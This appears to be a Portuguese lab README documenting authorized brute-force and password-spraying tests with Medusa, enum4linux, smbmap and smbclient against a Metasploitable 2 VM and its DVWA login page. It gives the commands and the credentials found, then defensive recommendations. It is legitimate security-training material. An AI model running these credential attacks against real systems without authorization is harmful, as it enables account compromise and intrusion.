# Testes de seguranÃ§a em laboratÃ³rio

DocumentaÃ§Ã£o dos testes autorizados realizados em Kali Linux contra o Metasploitable 2 (`192.168.56.102`) em ambiente VirtualBox.

## EvidÃªncias

- Documento Word: [Documentacao-dos-testes.docx](Documentacao-dos-testes.docx)
- Imagens: [`images/`](images/)
- Wordlists: [`wordlists/`](wordlists/)

## ServiÃ§os testados

- **FTP:** forÃ§a bruta com Medusa.
- **SMB:** password spraying, enumeraÃ§Ã£o de compartilhamentos e validaÃ§Ã£o com `smbclient`.
- **DVWA:** automaÃ§Ã£o de tentativas no formulÃ¡rio HTTP `/dvwa/login.php`.

## Wordlists simples

- `wordlists/users.txt` â€” usuÃ¡rios usados nos testes.
- `wordlists/pass.txt` â€” senhas usadas em FTP/DVWA.
- `wordlists/smb-users.txt` â€” usuÃ¡rios usados no password spraying SMB.
- `wordlists/senhas_spray.txt` â€” senhas usadas no password spraying SMB.

## Comandos principais

```bash
# FTP
medusa -h 192.168.56.102 -u users.txt -P pass.txt -M ftp

# DVWA
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http \
  -m PAGE:"/dvwa/login.php" \
  -m FORM:"username=^USER^&<campo-de-senha>=^PASS^&Login=Login" \
  -m "FAIL=Login failed" -t 1

# SMB â€” enumeraÃ§Ã£o e password spray
enum4linux -a 192.168.56.102
smbmap -H 192.168.56.102
medusa -h 192.168.56.102 -U smb-users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
smbclient -L 192.168.56.102 -U msfadmin
smbclient //192.168.56.102/msfadmin -U msfadmin
```

## ValidaÃ§Ã£o observada

- `msfadmin/123456` foi aceita pelo SMB e validada por autenticaÃ§Ã£o no `smbclient`.
- Tentativas no DVWA retornaram combinaÃ§Ãµes marcadas como `[SUCCESS]`, incluindo credenciais comuns.
- Foram enumerados compartilhamentos Samba, incluindo Ã¡reas como `IPC$`, `tmp` e `msfadmin`.

## RecomendaÃ§Ãµes principais

- Trocar senhas padrÃ£o e exigir senhas fortes e Ãºnicas.
- Ativar bloqueio temporizado, throttling e monitoramento de falhas.
- Desabilitar SMBv1, exigir SMBv2/3 com assinatura e restringir compartilhamentos.
- Substituir FTP por SFTP/FTPS e desabilitar autenticaÃ§Ã£o anÃ´nima.
- Remover contas padrÃ£o, aplicar menor privilÃ©gio e MFA quando disponÃ­vel.
- Segmentar a mÃ¡quina legada da rede de produÃ§Ã£o e atualizar ou retirar serviÃ§os obsoletos.

> **Aviso:** execute testes semelhantes somente em ambientes prÃ³prios ou com autorizaÃ§Ã£o expressa.